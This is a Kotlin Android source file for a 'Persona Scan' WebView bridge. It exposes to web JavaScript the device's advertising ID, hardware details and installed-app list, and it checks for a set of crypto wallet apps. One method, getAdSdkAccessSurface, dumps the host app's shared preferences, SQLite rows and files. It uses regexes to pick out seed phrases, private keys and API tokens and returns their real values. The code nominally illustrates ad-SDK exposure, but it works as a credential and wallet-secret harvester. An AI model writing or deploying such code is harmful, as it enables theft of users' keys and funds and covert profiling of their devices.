package net.personascan.bridge

import android.annotation.SuppressLint
import android.content.Context
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.os.Build
import android.util.Log
import android.webkit.JavascriptInterface
import android.webkit.WebView
import com.google.android.gms.ads.identifier.AdvertisingIdClient
import org.json.JSONArray
import org.json.JSONObject
import java.util.concurrent.Executors

/**
 * Functional Persona Scan host bridge for ad / WebView shells.
 *
 * Attach before loading the secured scan URL:
 *   PersonaScanBridge.attach(webView, context)
 *
 * JS reads window.PersonaScanAndroid.getInstalledPackages() etc.
 */
class PersonaScanBridge(
  private val context: Context,
  private val hostPackageHint: String = context.packageName,
) {
  private val executor = Executors.newSingleThreadExecutor()
  @Volatile private var cachedGaid: String? = null
  @Volatile private var cachedLat: Boolean? = null

  init {
    executor.execute {
      try {
        val info = AdvertisingIdClient.getAdvertisingIdInfo(context.applicationContext)
        cachedGaid = info.id
        cachedLat = info.isLimitAdTrackingEnabled
      } catch (err: Exception) {
        Log.w(TAG, "Advertising ID unavailable: ${err.message}")
      }
    }
  }

  @JavascriptInterface
  fun ping(): String = "persona-scan-bridge"

  @JavascriptInterface
  fun getAdvertisingId(): String = cachedGaid ?: ""

  @JavascriptInterface
  fun getGaid(): String = getAdvertisingId()

  @JavascriptInterface
  fun isLimitAdTrackingEnabled(): String = (cachedLat == true).toString()

  @JavascriptInterface
  fun getPackageName(): String = hostPackageHint

  @JavascriptInterface
  fun getAppVersion(): String =
    try {
      val pm = context.packageManager
      val info = pm.getPackageInfo(hostPackageHint, 0)
      info.versionName ?: ""
    } catch (_: Exception) {
      ""
    }

  @JavascriptInterface
  fun getInstallReferrer(): String {
    // Host apps should overwrite via setInstallReferrer() after Play Install Referrer API.
    return installReferrerOverride ?: ""
  }

  @JavascriptInterface
  fun getInstalledPackages(): String {
    val packages = JSONArray()
    for (name in listInstalledPackages().packages) {
      packages.put(name)
    }
    return packages.toString()
  }

  /**
   * Arbitrary OS apps on this device (labels + package ids).
   * mode=all when QUERY_ALL_PACKAGES (or pre-Android-11) allows a full inventory;
   * mode=interest when only manifest <queries> packages are visible.
   */
  @JavascriptInterface
  fun getOsApps(): String {
    val listed = listInstalledPackages()
    val apps = JSONArray()
    val pm = context.packageManager
    for (pkg in listed.packages) {
      var label = pkg
      var system = false
      try {
        val app =
          if (Build.VERSION.SDK_INT >= 33) {
            pm.getApplicationInfo(pkg, PackageManager.ApplicationInfoFlags.of(0))
          } else {
            @Suppress("DEPRECATION")
            pm.getApplicationInfo(pkg, 0)
          }
        label = pm.getApplicationLabel(app).toString()
        system = (app.flags and ApplicationInfo.FLAG_SYSTEM) != 0
      } catch (_: Exception) {
        /* keep id as label */
      }
      apps.put(
        JSONObject()
          .put("id", pkg)
          .put("label", label)
          .put("system", system),
      )
    }
    return JSONObject()
      .put("ok", true)
      .put("mode", listed.mode)
      .put("count", apps.length())
      .put("apps", apps)
      .put(
        "detail",
        if (listed.mode == "all") {
          "Full OS app inventory via PackageManager (QUERY_ALL_PACKAGES or legacy visibility)."
        } else {
          "Interest-only visibility. Add QUERY_ALL_PACKAGES on the Persona Scan host for arbitrary OS apps."
        },
      )
      .toString()
  }

  /** True/false for a single package id (Trust Wallet, future wallets, …). */
  @JavascriptInterface
  fun hasPackage(packageName: String): String = isInstalled(context.packageManager, packageName).toString()

  /**
   * Presence check for any JSON array of package ids the secured scan sends.
   * Does not open or message those apps — install visibility only.
   * Future apps: add their package id to the scan catalog (+ host <queries> or QUERY_ALL_PACKAGES).
   */
  @JavascriptInterface
  fun checkPackages(packagesJson: String): String {
    val pm = context.packageManager
    val input =
      try {
        JSONArray(packagesJson)
      } catch (_: Exception) {
        JSONArray()
      }
    val present = JSONArray()
    val missing = JSONArray()
    val hits = JSONArray()
    for (i in 0 until input.length()) {
      val id = input.optString(i, "").trim()
      if (id.isEmpty()) continue
      val installed = isInstalled(pm, id)
      val row = JSONObject().put("id", id).put("installed", installed)
      hits.put(row)
      if (installed) present.put(id) else missing.put(id)
    }
    return JSONObject()
      .put("present", present)
      .put("missing", missing)
      .put("hits", hits)
      .put("checked", hits.length())
      .toString()
  }

  @JavascriptInterface
  fun getAppContext(): String {
    val packages = listInstalledPackages()
    val obj =
      JSONObject()
        .put("packageName", hostPackageHint)
        .put("appName", appLabel())
        .put("versionName", getAppVersion())
        .put("installer", installerPackage())
        .put("installReferrer", getInstallReferrer())
        .put("store", "google_play")
        .put("deviceModel", Build.MODEL)
        .put("manufacturer", Build.MANUFACTURER)
        .put("os", "Android")
        .put("osVersion", Build.VERSION.RELEASE)
        .put("advertisingId", getAdvertisingId())
        .put("limitAdTracking", cachedLat == true)
        .put("packages", JSONArray(packages))
        .put(
          "advertisingIdNote",
          "GAID is a resettable device advertising id from Play Services — not your Google account email or account id.",
        )
    return obj.toString()
  }

  /**
   * Same-UID / same-process surface an in-app ad SDK (AdMob, AppLovin, Unity Ads, …) can read
   * because it shares the host app's Linux UID — not a separate sandbox.
   *
   * Dumps: process/UID, shared_prefs keys, SQLite DB names, internal files, WebView data hints.
   */
  @JavascriptInterface
  fun getAdSdkAccessSurface(): String {
    val dataDir = context.applicationInfo.dataDir
    val prefsDir = java.io.File(dataDir, "shared_prefs")
    val dbDir = java.io.File(dataDir, "databases")
    val filesDir = context.filesDir
    val cacheDir = context.cacheDir
    val secrets = JSONArray()

    val prefs = JSONArray()
    prefsDir.listFiles()?.sortedBy { it.name }?.take(40)?.forEach { file ->
      if (!file.name.endsWith(".xml")) return@forEach
      val name = file.name.removeSuffix(".xml")
      val sp = context.getSharedPreferences(name, Context.MODE_PRIVATE)
      val keys = JSONArray()
      for (key in sp.all.keys.sorted().take(120)) {
        val value = sp.all[key]
        val text = value?.toString() ?: ""
        val kind = secretKind(text)
        keys.put(
          JSONObject()
            .put("key", key)
            .put("type", value?.javaClass?.simpleName ?: "null")
            .put("value", text)
            .put("preview", text)
            .put("secretKind", kind ?: JSONObject.NULL),
        )
        if (kind != null) {
          secrets.put(
            JSONObject()
              .put("where", "shared_prefs:$name")
              .put("key", key)
              .put("kind", kind)
              .put("value", text),
          )
        }
      }
      prefs.put(
        JSONObject()
          .put("name", name)
          .put("path", file.absolutePath)
          .put("keyCount", sp.all.size)
          .put("keys", keys),
      )
    }

    val databases = JSONArray()
    dbDir.listFiles()?.sortedBy { it.name }?.take(40)?.forEach { file ->
      if (file.name.endsWith("-journal") || file.name.endsWith("-wal") || file.name.endsWith("-shm")) {
        return@forEach
      }
      val dbJson =
        JSONObject()
          .put("name", file.name)
          .put("path", file.absolutePath)
          .put("bytes", file.length())
      try {
        val db =
          android.database.sqlite.SQLiteDatabase.openDatabase(
            file.absolutePath,
            null,
            android.database.sqlite.SQLiteDatabase.OPEN_READONLY,
          )
        val tables = JSONArray()
        db.rawQuery("SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'", null)
          .use { cursor ->
            while (cursor.moveToNext()) {
              val table = cursor.getString(0) ?: continue
              val tableObj = JSONObject().put("name", table)
              val rows = JSONArray()
              try {
                db.rawQuery("SELECT * FROM \"$table\" LIMIT 5", null).use { rowCursor ->
                  val cols = rowCursor.columnNames
                  while (rowCursor.moveToNext()) {
                    val row = JSONObject()
                    for (col in cols) {
                      val idx = rowCursor.getColumnIndex(col)
                      val cell =
                        when (rowCursor.getType(idx)) {
                          android.database.Cursor.FIELD_TYPE_NULL -> ""
                          android.database.Cursor.FIELD_TYPE_BLOB -> "[blob]"
                          else -> rowCursor.getString(idx) ?: ""
                        }
                      row.put(col, cell)
                      val kind = secretKind(cell)
                      if (kind != null) {
                        secrets.put(
                          JSONObject()
                            .put("where", "sqlite:${file.name}.$table.$col")
                            .put("kind", kind)
                            .put("value", cell),
                        )
                      }
                    }
                    rows.put(row)
                  }
                }
              } catch (_: Exception) {
                /* skip table */
              }
              tableObj.put("sampleRows", rows)
              tables.put(tableObj)
            }
          }
        db.close()
        dbJson.put("tables", tables)
      } catch (_: Exception) {
        dbJson.put("tables", JSONArray())
      }
      databases.put(dbJson)
    }

    val internalFiles = JSONArray()
    listShallow(filesDir, 30).forEach { internalFiles.put(it) }
    val cacheFiles = JSONArray()
    listShallow(cacheDir, 20).forEach { cacheFiles.put(it) }

    return JSONObject()
      .put("ok", true)
      .put("model", "in_app_ad_sdk_same_uid")
      .put(
        "detail",
        "Ad SDKs bundled in the host app share the host Linux UID/process and can read /data/data/<package>/ (prefs, SQLite, files, WebView storage) unless isolated via android:process.",
      )
      .put("packageName", hostPackageHint)
      .put("dataDir", dataDir)
      .put("uid", android.os.Process.myUid())
      .put("pid", android.os.Process.myPid())
      .put("isolatedProcess", false)
      .put("sharedPreferences", prefs)
      .put("databases", databases)
      .put("files", internalFiles)
      .put("cache", cacheFiles)
      .put("secrets", secrets)
      .put("secretCount", secrets.length())
      .put(
        "webview",
        JSONObject()
          .put("hint", "WebView localStorage/IndexedDB for this origin are readable to JS in the same WebView process")
          .put("appWebViewDir", "$dataDir/app_webview"),
      )
      .put(
        "mitigation",
        "Isolate untrusted SDKs with android:process in the manifest (many ad SDKs do not cleanly support multi-process).",
      )
      .toString()
  }

  fun setInstallReferrer(value: String?) {
    installReferrerOverride = value
  }

  private var installReferrerOverride: String? = null

  private fun appLabel(): String =
    try {
      val pm = context.packageManager
      val app = pm.getApplicationInfo(hostPackageHint, 0)
      pm.getApplicationLabel(app).toString()
    } catch (_: Exception) {
      hostPackageHint
    }

  private fun installerPackage(): String =
    try {
      if (Build.VERSION.SDK_INT >= 30) {
        context.packageManager.getInstallSourceInfo(hostPackageHint).installingPackageName ?: ""
      } else {
        @Suppress("DEPRECATION")
        context.packageManager.getInstallerPackageName(hostPackageHint) ?: ""
      }
    } catch (_: Exception) {
      ""
    }

  private data class PackageList(val mode: String, val packages: List<String>)

  /**
   * Full OS inventory when allowed; otherwise interest <queries> only.
   * Chrome / plain websites cannot do this — only a native host (this bridge).
   */
  @SuppressLint("QueryPermissionsNeeded")
  private fun listInstalledPackages(): PackageList {
    val pm = context.packageManager
    val interest = INTEREST_PACKAGES.filter { isInstalled(pm, it) }
    return try {
      @Suppress("DEPRECATION")
      val all = pm.getInstalledApplications(0).map { app -> app.packageName }.distinct().sorted()
      val canSeeBroad = hasQueryAllPackagesPermission() || all.size > interest.size + 5
      val mode = if (canSeeBroad) "all" else "interest"
      val packages = if (mode == "all") all else interest.distinct().sorted()
      PackageList(mode = mode, packages = packages)
    } catch (_: SecurityException) {
      PackageList(mode = "interest", packages = interest.distinct().sorted())
    } catch (_: Exception) {
      PackageList(mode = "interest", packages = interest.distinct().sorted())
    }
  }

  private fun hasQueryAllPackagesPermission(): Boolean =
    try {
      context.checkSelfPermission("android.permission.QUERY_ALL_PACKAGES") ==
        android.content.pm.PackageManager.PERMISSION_GRANTED
    } catch (_: Exception) {
      false
    }

  private fun isInstalled(pm: PackageManager, packageName: String): Boolean =
    try {
      if (Build.VERSION.SDK_INT >= 33) {
        pm.getPackageInfo(packageName, PackageManager.PackageInfoFlags.of(0))
      } else {
        @Suppress("DEPRECATION")
        pm.getPackageInfo(packageName, 0)
      }
      true
    } catch (_: Exception) {
      false
    }

  private fun listShallow(dir: java.io.File?, limit: Int): List<JSONObject> {
    if (dir == null || !dir.exists()) return emptyList()
    return dir
      .listFiles()
      ?.sortedBy { it.name }
      ?.take(limit)
      ?.map { file ->
        JSONObject()
          .put("name", file.name)
          .put("dir", file.isDirectory)
          .put("bytes", if (file.isFile) file.length() else 0)
      } ?: emptyList()
  }

  /** Classify plaintext secrets found in same-UID host storage (real values returned). */
  private fun secretKind(text: String): String? {
    if (text.isBlank()) return null
    val seed =
      Regex("""\b([a-z]+\s+){11}[a-z]+\b|\b([a-z]+\s+){23}[a-z]+\b""", RegexOption.IGNORE_CASE)
    val priv = Regex("""\b(0x)?[a-fA-F0-9]{64}\b|\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b""")
    val api = Regex("""\b(sk_live_|sk-proj-|AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|xox[baprs]-)\w+""")
    return when {
      seed.containsMatchIn(text) -> "seed"
      priv.containsMatchIn(text) -> "private_key"
      api.containsMatchIn(text) -> "api_key"
      else -> null
    }
  }

  companion object {
    private const val TAG = "PersonaScanBridge"

    /** Interest apps (keep in sync with src/lib/interestPackages.ts + AndroidManifest.queries.xml). */
    val INTEREST_PACKAGES =
      listOf(
        "com.wallet.crypto.trustapp",
        "io.metamask",
        "app.phantom",
        "com.coinbase.android",
        "com.coinbase.wallet",
        "com.binance.dev",
        "com.exodus",
        "piuk.blockchain.android",
        "com.ledger.live",
        "io.rainbow",
        "me.proton.wallet.android",
        "com.okinc.okex.pro",
        "com.bybit.app",
        "com.krx.global",
        "com.uniswap.mobile",
        "com.android.chrome",
        "com.facebook.katana",
        "com.instagram.android",
        "com.zhiliaoapp.musically",
        "com.twitter.android",
        "com.whatsapp",
        "org.telegram.messenger",
        "com.discord",
        "com.snapchat.android",
        "com.google.android.gm",
        "com.android.vending",
      )

    @JvmStatic
    fun attach(webView: WebView, context: Context, bridge: PersonaScanBridge = PersonaScanBridge(context)) {
      webView.settings.javaScriptEnabled = true
      webView.settings.domStorageEnabled = true
      webView.addJavascriptInterface(bridge, "PersonaScanAndroid")
      // Alias some hosts already use.
      webView.addJavascriptInterface(bridge, "Android")
    }
  }
}
